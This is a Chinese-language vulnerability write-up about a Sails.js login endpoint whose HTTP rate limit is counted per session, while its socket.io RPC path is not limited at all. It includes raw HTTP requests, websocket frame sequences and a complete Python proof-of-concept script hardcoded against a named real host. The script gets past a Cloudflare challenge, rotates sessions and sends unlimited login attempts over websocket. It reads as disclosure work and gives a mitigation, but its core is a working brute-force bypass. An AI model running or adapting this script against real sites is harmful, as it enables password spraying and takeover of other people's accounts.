# Sails.js 登录：HTTP 限速按会话计数 + socket.io RPC 不受限 → 无限口令尝试

## 适用面 / 前提

- 目标是 **Sails.js** 应用（cookie 名 `sails.sid`、路径 `PUT /api/v1/entrance/login`、错误标识 `X-Exit: badCombo`、socket.io 带 `__sails_io_sdk_*` 参数）。
- 登录动作**无验证码**（`captchadata` 可空）或验证码可略。
- 零账号前置：
  - 本目标 `GET /login/`（**必须带尾斜杠**）→ 200，下发 `Set-Cookie: sails.sid=...; HttpOnly; Secure; SameSite=Lax`，页面内 `_csrf: unescape('...')`。
  - 对照：精确 `/login` 与 `/login?x=1` 返回 **403 `cf-mitigated: challenge`**（Cloudflare 托管挑战）。

## ① 免挑战拿会话与 CSRF

```http
GET /login/ HTTP/1.1
Host: <host>
User-Agent: <真实浏览器 UA>
```

期望：`200 OK` + `Set-Cookie: sails.sid=s%3A...`；HTML 中 `_csrf: unescape('...')`。
失败常见原因：漏尾斜杠被 CF 403 挑战；UA 为空/curl 默认 UA；走了系统代理看到代理页。

## ② 真实登录入口（无验证码，失败统一 badCombo）

```http
PUT /api/v1/entrance/login HTTP/1.1
Host: <host>
Content-Type: application/json
x-csrf-token: <_csrf>
Cookie: sails.sid=<sid>

{"_csrf":"<_csrf>","emailAddress":"<probe@example.com>","password":"<wrong>"}
```

期望：`401 Unauthorized`（text/plain）+ `X-Exit: badCombo`。
判据：**不带 CSRF → 403**，带上即进入口令比对（CSRF 是唯一门禁，无验证码）。
只对自控/一次性邮箱或授权测试账号尝试。

## ③ HTTP 限速存在，但计数键是会话

0.1s 间隔连发上一步：

| 次数 | 结果 |
|---|---|
| 1–3 | 401 `X-Exit: badCombo` |
| 4+ | **429 Too Many Requests**，`Retry-After: 86400`，品牌化 "Request blocked" HTML，后续持续 429 |

`GET /login/` 新建会话后同 IP 立刻再 PUT → **401 badCombo**（不是 429）。
→ 限速 key = `sails.sid`，不是源 IP；轮换会话即可无限重置配额。

## ④ socket.io RPC 走同一 login action，完全不受 HTTP 限速

用**已被 429 锁定**的 `sails.sid` + `_csrf`：

```
wss://<host>/socket.io/?EIO=3&transport=websocket&__sails_io_sdk_version=1.2.1&__sails_io_sdk_platform=browser&__sails_io_sdk_language=javascript
握手头：Cookie: sails.sid=<被锁定的 sid>
        Origin: https://<host>
```

帧序列：

```
（收 engine.io open 包）
→ 40
→ 42["put",{"url":"/api/v1/entrance/login","data":{"emailAddress":"<probe@example.com>","password":"<wrong>","_csrf":"<csrf>"},"headers":{"x-csrf-token":"<csrf>"}}]
← 43[{...}]   或   42["<event>",{...}]
```

实测 ack：`statusCode=401`、`headers.X-Exit=badCombo`，单次 0.47–0.56s，**连续 10 次零 429、零锁定**。
socket 之后同会话再走 HTTP → 仍 `429`（`Retry-After: 86388`），两条通道计数互不相干。

## 判定标准（三条同时满足）

1. HTTP 第 4 次即 429 且 `Retry-After` 极大（限速存在）；
2. 换会话后同 IP 立即 401（限速键=会话，非 IP）；
3. 同一被 429 锁定的会话经 socket.io RPC 连续 N≥10 次全部 401 `X-Exit: badCombo` 且无 429。

## 常见假阴性

- 系统代理：curl 必须 `--noproxy '*'`，requests 必须 `trust_env=False`。
- `/login` 不带尾斜杠 → CF 403 challenge，被误判"拿不到会话"。
- 漏发 `40`（不进默认 namespace）或 EIO 写成 4 → 收不到 ack。
- 漏 `_csrf` / `x-csrf-token` → 403，被误判"接口不通"。
- 若目标在 WS 侧也加计数（本目标没有），需回到换会话路线确认。

## 影响

无限制在线口令强度/凭据复用验证通道：任意账号（含管理员）可被无限速喷洒，HTTP 层 24h 锁定拦不住 WS 通道。缓解应把限速 key 改为 (账号, 源 IP) 并让 HTTP 与 socket.io 共用同一计数器。

## 验证脚本

```python
#!/usr/bin/env python3
import json, re, sys, time, urllib.parse
import requests, websocket   # pip install requests websocket-client

HOST = "nonkyc.io"; BASE = f"https://{HOST}"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
LOGIN_PATH = "/api/v1/entrance/login"

def new_session():
    s = requests.Session(); s.trust_env = False
    s.headers.update({"User-Agent": UA, "Accept": "text/html,application/xhtml+xml"})
    r = s.get(BASE + "/login/", timeout=20)          # 尾斜杠：不过 CF 挑战
    assert r.status_code == 200, r.status_code
    m = re.search(r"_csrf\s*:\s*unescape\('([^']+)'\)", r.text) or \
        re.search(r'_csrf\s*:\s*"([^"]+)"', r.text)
    csrf = urllib.parse.unquote(m.group(1))
    return s, s.cookies.get("sails.sid"), csrf

def login_http(s, sid, csrf, email, password):
    r = s.put(BASE + LOGIN_PATH,
              headers={"Content-Type": "application/json", "x-csrf-token": csrf,
                       "Cookie": f"sails.sid={sid}", "Origin": BASE,
                       "Referer": BASE + "/login/"},
              data=json.dumps({"_csrf": csrf, "emailAddress": email,
                               "password": password}), timeout=20)
    return r.status_code, r.headers.get("X-Exit") or r.headers.get("x-exit")

def ws_login(url, sid, csrf, email, password, timeout=20):
    ws = websocket.create_connection(url, timeout=timeout, header=[
        f"Cookie: sails.sid={sid}", f"Origin: {BASE}", f"User-Agent: {UA}"])
    ws.recv(); ws.send("40")                          # 进入默认 namespace
    ws.send("42" + json.dumps(["put", {
        "url": LOGIN_PATH,
        "data": {"emailAddress": email, "password": password, "_csrf": csrf},
        "headers": {"x-csrf-token": csrf}}], separators=(",", ":")))
    ack, deadline = None, time.time() + timeout
    while time.time() < deadline:
        f = ws.recv()
        if isinstance(f, str) and f.startswith("43"):
            ack = json.loads(f[2:]); break
        if isinstance(f, str) and f.startswith("42"):
            ack = {"event": json.loads(f[2:])}; break
    ws.close(); return ack

s, sid, csrf = new_session()
for i in range(6):
    print("[http]", i + 1, login_http(s, sid, csrf, "probe@example.com", "WrongPass123!"))
s2, sid2, csrf2 = new_session()
print("[http] 新会话", login_http(s2, sid2, csrf2, "probe@example.com", "WrongPass123!"))

wsurl = (f"wss://{HOST}/socket.io/?EIO=3&transport=websocket"
         "&__sails_io_sdk_version=1.2.1&__sails_io_sdk_platform=browser"
         "&__sails_io_sdk_language=javascript")
for i in range(10):
    print("[ws]", i + 1, ws_login(wsurl, sid, csrf, "probe@example.com", "WrongPass123!"))
print("[http] socket 之后同会话", login_http(s, sid, csrf, "probe@example.com", "WrongPass123!"))
```